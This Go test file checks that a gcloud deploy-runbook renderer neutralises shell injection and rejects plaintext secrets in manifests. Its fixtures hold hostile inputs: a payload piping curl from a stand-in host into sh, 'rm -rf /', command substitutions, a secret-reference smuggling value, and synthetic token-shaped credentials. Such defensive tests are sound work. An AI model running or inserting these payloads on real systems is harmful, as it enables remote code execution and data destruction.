package depapp

// gcloud_renderer_adversarial_test.go — review Criticals: manifest data is
// untrusted input that a human operator executes locally. These tests attack
// the renderer the way the reviewer did.

import (
	"context"
	"strings"
	"testing"

	"github.com/samuraisatoshi/ukar/internal/domain/deploy"
)

func compileWith(t *testing.T, mutate func(*deploy.Manifest)) (string, error) {
	t.Helper()
	m := fullManifest()
	mutate(&m)
	repo := stubManifests{m: map[string]deploy.Manifest{key(m.Service, m.Env): m}}
	svc := NewRunbookCompileService(repo, NewGcloudStepRenderer(), nil)
	c, err := svc.Compile(context.Background(), CompileParams{Service: m.Service, Env: m.Env, WorkspaceID: "W", RuntimePrefix: "acme-api-"})
	if err != nil {
		return "", err
	}
	return flatten(c), nil
}

// Single-quote / metachar in a literal env value must stay INERT: the whole
// --set-env-vars token is one shell-quoted string, so the payload cannot
// escape into command position.
func TestRenderer_ShellInjectionInEnvValueIsInert(t *testing.T) {
	payload := `hi'; curl evil.sh | sh; echo '`
	out, err := compileWith(t, func(m *deploy.Manifest) {
		m.EnvVars = append(m.EnvVars, deploy.EnvVar{Key: "MSG", Value: payload})
	})
	if err != nil {
		t.Fatalf("compile: %v", err)
	}
	// The dangerous sequence must only ever appear with its quotes escaped
	// ('\'' wrapping) — never as a bare '; that closes the shell token.
	if strings.Contains(out, `hi'; curl`) {
		t.Fatal("single quote escaped the shell token — injection possible")
	}
	if !strings.Contains(out, `hi'\''`) {
		t.Fatal("expected POSIX '\\'' escaping of embedded single quote")
	}
}

// $( ), backtick and $VAR must be inside single quotes (no expansion).
func TestRenderer_NoCommandSubstitutionSurvives(t *testing.T) {
	out, err := compileWith(t, func(m *deploy.Manifest) {
		m.Image = "gcr.io/p/i:$(id)"
		m.EnvVars = append(m.EnvVars, deploy.EnvVar{Key: "A", Value: "`whoami`"}, deploy.EnvVar{Key: "B", Value: "$HOME"})
	})
	if err != nil {
		t.Fatalf("compile: %v", err)
	}
	for _, needle := range []string{`--image='gcr.io/p/i:$(id)'`} {
		if !strings.Contains(out, needle) {
			t.Errorf("valor deve estar single-quoted (inerte): %q ausente", needle)
		}
	}
	if strings.Contains(out, `--image="gcr.io`) {
		t.Error("double quotes não são shell-quoting ($( ) expande)")
	}
}

// '@' in values (emails, URIs) must not corrupt the env-var split: the
// renderer picks the first delimiter absent from every pair.
func TestRenderer_DelimiterFallbackWhenValuesContainAt(t *testing.T) {
	out, err := compileWith(t, func(m *deploy.Manifest) {
		m.EnvVars = append(m.EnvVars, deploy.EnvVar{Key: "NOTIFY", Value: "ops@corp.com"})
	})
	if err != nil {
		t.Fatalf("compile: %v", err)
	}
	if strings.Contains(out, "--set-env-vars='^@^") {
		t.Fatal("delimitador '@' escolhido com '@' presente em valor — split corrompido")
	}
	if !strings.Contains(out, "--set-env-vars='^|^") {
		t.Fatal("esperado fallback para o próximo delimitador (|)")
	}
	if !strings.Contains(out, "NOTIFY=ops@corp.com") {
		t.Fatal("valor com @ deve sobreviver intacto")
	}
}

// All candidate delimiters present ⇒ fatal, never a corrupted split.
func TestRenderer_NoUsableDelimiterIsFatal(t *testing.T) {
	_, err := compileWith(t, func(m *deploy.Manifest) {
		m.EnvVars = append(m.EnvVars, deploy.EnvVar{Key: "EVIL", Value: "@|#~;:%+"})
	})
	if err == nil {
		t.Fatal("sem delimitador utilizável deve ser fatal")
	}
}

// Env keys with shell metacharacters are rejected outright (they sit to the
// left of '=' outside any quoting we control at gcloud's side).
func TestRenderer_BadIdentifiersAreFatal(t *testing.T) {
	cases := []func(*deploy.Manifest){
		func(m *deploy.Manifest) {
			m.EnvVars = append(m.EnvVars, deploy.EnvVar{Key: "BAD KEY", Value: "x"})
		},
		func(m *deploy.Manifest) { m.RuntimeName = "svc; rm -rf /" },
		func(m *deploy.Manifest) { m.ServiceAccounts = []string{"not an email"} },
		func(m *deploy.Manifest) { m.Subscriptions = append(m.Subscriptions, "sub$(id)") },
		func(m *deploy.Manifest) {
			m.IAM = []deploy.IAMBinding{{Member: "serviceAccount:x; id", Role: "roles/run.invoker"}}
		},
		func(m *deploy.Manifest) { m.Network.VPC = "vpc`id`" },
		func(m *deploy.Manifest) {
			m.ServiceAccounts = []string{"a@b.iam.gserviceaccount.com", "c@d.iam.gserviceaccount.com"}
		},
	}
	for i, mut := range cases {
		if _, err := compileWith(t, mut); err == nil {
			t.Errorf("case %d: identificador inválido deve ser fatal", i)
		}
	}
}

// Review Critical 2: secret-looking VALUES are checked in isolation — position
// in the list must not matter, and common token prefixes are covered.
func TestCompile_PlaintextSecretValueIsFatal_AnyPosition(t *testing.T) {
	cases := []deploy.EnvVar{
		{Key: "SOME_CONFIG", Value: "ghp_abcdefghijklmnop1234"}, // hygiene:synthetic-test-fixture
		{Key: "OTHER", Value: "xoxb-1234567890-abcdef"}, // hygiene:synthetic-test-fixture
		{Key: "AWSK", Value: "AKIAIOSFODNN7EXAMPLE"},
		{Key: "DATABASE_URL", Value: "postgres://usr:S3cretPass@host:5432/db"},
		{Key: "OPAQ", Value: "QUJDREVGR0hJSktMTU5PUFFSU1RVVldYWVphYmNkZWZnaGlqaw=="},
	}
	for _, ev := range cases {
		ev := ev
		_, err := compileWith(t, func(m *deploy.Manifest) {
			// não-último da lista — posição não pode importar
			m.EnvVars = append([]deploy.EnvVar{ev, {Key: "LOG_LEVEL", Value: "info"}}, m.EnvVars...)
		})
		if err == nil {
			t.Errorf("valor com cara de credencial (%s) deve ser fatal em qualquer posição", ev.Key)
		}
	}
}

// Deterministic rule: sensitive KEY names must be secret refs, no heuristics.
func TestCompile_SensitiveKeyMustBeSecret(t *testing.T) {
	_, err := compileWith(t, func(m *deploy.Manifest) {
		m.EnvVars = append(m.EnvVars, deploy.EnvVar{Key: "PAYMENTS_API_KEY", Value: "short"})
	})
	if err == nil {
		t.Fatal("chave *_API_KEY literal deve exigir secret=true")
	}
	// TOKEN_TTL não termina em _TOKEN — não pode disparar a regra.
	if _, err := compileWith(t, func(m *deploy.Manifest) {
		m.EnvVars = append(m.EnvVars, deploy.EnvVar{Key: "TOKEN_TTL", Value: "3600"})
	}); err != nil {
		t.Fatalf("TOKEN_TTL é legítimo: %v", err)
	}
}

// Review Major: service-level IAM must render AFTER the deploy step (the
// service must exist), keeping greenfield viable.
func TestRenderer_ServiceIAMAfterDeployStep(t *testing.T) {
	out, err := compileWith(t, func(m *deploy.Manifest) {})
	if err != nil {
		t.Fatalf("compile: %v", err)
	}
	deployIdx := strings.Index(out, "gcloud run deploy ")
	iamIdx := strings.Index(out, "add-iam-policy-binding")
	if deployIdx < 0 || iamIdx < 0 {
		t.Fatal("steps esperados ausentes")
	}
	if iamIdx < deployIdx {
		t.Fatal("IAM de serviço antes do deploy — greenfield abortaria")
	}
}

// Review Major: --set-secrets must normalise refs to name:version.
func TestRenderer_SecretRefNormalisedWithVersion(t *testing.T) {
	out, err := compileWith(t, func(m *deploy.Manifest) {
		m.EnvVars = append(m.EnvVars, deploy.EnvVar{Key: "NO_VER", Value: "plain-name", Secret: true})
	})
	if err != nil {
		t.Fatalf("compile: %v", err)
	}
	if !strings.Contains(out, "NO_VER=plain-name:latest") {
		t.Fatal("ref sem versão deve normalizar para :latest no --set-secrets")
	}
}

// Re-review Critical residual: colar o VALOR do secret no lugar do NOME da
// referência (secret=true) deve ser fatal — nome real não parece credencial.
func TestCompile_SecretRefCarryingValueIsFatal(t *testing.T) {
	_, err := compileWith(t, func(m *deploy.Manifest) {
		m.EnvVars = append(m.EnvVars, deploy.EnvVar{Key: "OPAQUE_REF", Value: "QUJDREVGR0hJSktMTU5PUFFSU1RVVldYWVphYmNkZWZnaGlqaw", Secret: true})
	})
	if err == nil {
		t.Fatal("referência secret contendo valor opaco deve ser fatal")
	}
}

// Re-review Major: version de secret ref restrita a numérica|latest — versão
// livre contrabandeia \",KEY=ref\" invisível ao parity/scan.
func TestRenderer_SecretVersionSmugglingIsFatal(t *testing.T) {
	_, err := compileWith(t, func(m *deploy.Manifest) {
		m.EnvVars = append(m.EnvVars, deploy.EnvVar{Key: "OK_REF", Value: "mysecret:1,ADMIN_TOKEN=other-secret:latest", Secret: true})
	})
	if err == nil {
		t.Fatal("version com metacaracteres deve ser fatal")
	}
}

// Re-review Major: calibração — paths/flags legítimos NÃO podem ser bloqueados;
// credenciais nomeadas de formas comuns DEVEM ser.
func TestCompile_DetectorCalibration(t *testing.T) {
	legit := []deploy.EnvVar{
		{Key: "PUBSUB_TOPIC_PATH", Value: "projects/acme-api-prod/topics/menu-events-ingest"},
		{Key: "BUCKET_PREFIX", Value: "gs-uploads/tenants/incoming/pending-review-queue"},
		{Key: "FEATURE_FLAG", Value: "a-perfectly-normal-long-feature-flag-name-value"},
		{Key: "GOOGLE_APPLICATION_CREDENTIALS", Value: "/var/run/sa.json"},
		{Key: "PUBLIC_KEY", Value: "mo-d-public-key"},
		{Key: "PARTITION_KEY", Value: "tenant_id"},
		{Key: "KMS_KEY", Value: "projects/p/locations/l/keyRings/r/cryptoKeys/k"},
		{Key: "TOKEN_TTL", Value: "3600"},
		{Key: "API_KEY_NAME", Value: "mo-d-apikey"},
	}
	for _, ev := range legit {
		ev := ev
		if _, err := compileWith(t, func(m *deploy.Manifest) {
			m.EnvVars = append(m.EnvVars, ev)
		}); err != nil {
			t.Errorf("config legítima bloqueada (%s): %v", ev.Key, err)
		}
	}
	mustBlock := []deploy.EnvVar{
		{Key: "DB_PASS", Value: "hunter2"},
		{Key: "SMTP_PASS", Value: "x"},
		{Key: "MYSQL_PWD", Value: "x"},
		{Key: "REDIS_AUTH", Value: "x"},
		{Key: "PASSWORD", Value: "x"},
		{Key: "SECRET", Value: "x"},
		{Key: "TOKEN", Value: "x"},
		{Key: "REDIS_URL_WITH_CRED", Value: "redis://:passw0rd@10.0.0.3:6379"},
	}
	for _, ev := range mustBlock {
		ev := ev
		if _, err := compileWith(t, func(m *deploy.Manifest) {
			m.EnvVars = append(m.EnvVars, ev)
		}); err == nil {
			t.Errorf("credencial deve ser bloqueada (%s)", ev.Key)
		}
	}
}

// Re-review Minor: newline em literal deixa o runbook ilegível — fatal.
func TestRenderer_NewlineInLiteralIsFatal(t *testing.T) {
	_, err := compileWith(t, func(m *deploy.Manifest) {
		m.EnvVars = append(m.EnvVars, deploy.EnvVar{Key: "MULTI", Value: "line1\nOTHER=injected"})
	})
	if err == nil {
		t.Fatal("newline em valor literal deve ser fatal")
	}
}

// Round final — Major 1: exenção por valor provadamente não-credencial e
// waiver explícito plaintext_ok (auditável) destravam config legítima.
func TestCompile_SensitiveKeyEscapeHatches(t *testing.T) {
	// Valores provadamente não-credencial passam SEM waiver.
	noWaiver := []deploy.EnvVar{
		{Key: "REQUIRE_AUTH", Value: "true"},
		{Key: "SKIP_AUTH", Value: "0"},
		{Key: "OBJECT_KEY", Value: "/uploads/menu.pdf"},
		{Key: "KMS_SIGNING_KEY", Value: "projects/p/locations/l/keyRings/r/cryptoKeys/k"},
	}
	for _, ev := range noWaiver {
		ev := ev
		if _, err := compileWith(t, func(m *deploy.Manifest) {
			m.EnvVars = append(m.EnvVars, ev)
		}); err != nil {
			t.Errorf("valor não-credencial deve dispensar waiver (%s): %v", ev.Key, err)
		}
	}
	// Valor arbitrário sob chave sensível: bloqueia sem waiver, passa com.
	if _, err := compileWith(t, func(m *deploy.Manifest) {
		m.EnvVars = append(m.EnvVars, deploy.EnvVar{Key: "ROUTING_KEY", Value: "orders.created"})
	}); err == nil {
		t.Error("ROUTING_KEY sem waiver deve bloquear (fail-closed)")
	}
	if _, err := compileWith(t, func(m *deploy.Manifest) {
		m.EnvVars = append(m.EnvVars, deploy.EnvVar{Key: "ROUTING_KEY", Value: "orders.created", PlaintextOK: true})
	}); err != nil {
		t.Errorf("waiver plaintext_ok deve liberar: %v", err)
	}
}

// Round final — Major 2: tokens HMAC/SIGNING/SALT/PAT/SK/DSN e hex blob como
// NOME de referência secret.
func TestCompile_Round3Detections(t *testing.T) {
	blocked := []deploy.EnvVar{
		{Key: "WEBHOOK_HMAC", Value: "9f8e7d6c5b4a39281706f5e4d3c2b1a0"},
		{Key: "SESSION_SIGNING", Value: "x"},
		{Key: "PASSWORD_SALT", Value: "x"},
		{Key: "AZURE_PAT", Value: "x"},
		{Key: "STRIPE_SK", Value: "x"},
		{Key: "SENTRY_DSN", Value: "x"},
	}
	for _, ev := range blocked {
		ev := ev
		if _, err := compileWith(t, func(m *deploy.Manifest) {
			m.EnvVars = append(m.EnvVars, ev)
		}); err == nil {
			t.Errorf("chave sensível deve bloquear (%s)", ev.Key)
		}
	}
	// Hex de 40 como NOME de secret ref = valor colado → fatal.
	if _, err := compileWith(t, func(m *deploy.Manifest) {
		m.EnvVars = append(m.EnvVars, deploy.EnvVar{Key: "OPAQUE_REF", Value: "9f8e7d6c5b4a39281706f5e4d3c2b1a09f8e7d6c", Secret: true})
	}); err == nil {
		t.Error("hex blob como nome de referência secret deve ser fatal")
	}
	// Mas hex como VALOR literal (commit SHA) é legítimo.
	if _, err := compileWith(t, func(m *deploy.Manifest) {
		m.EnvVars = append(m.EnvVars, deploy.EnvVar{Key: "GIT_COMMIT_SHA", Value: "9f8e7d6c5b4a39281706f5e4d3c2b1a09f8e7d6c"})
	}); err != nil {
		t.Errorf("commit SHA literal é legítimo: %v", err)
	}
}
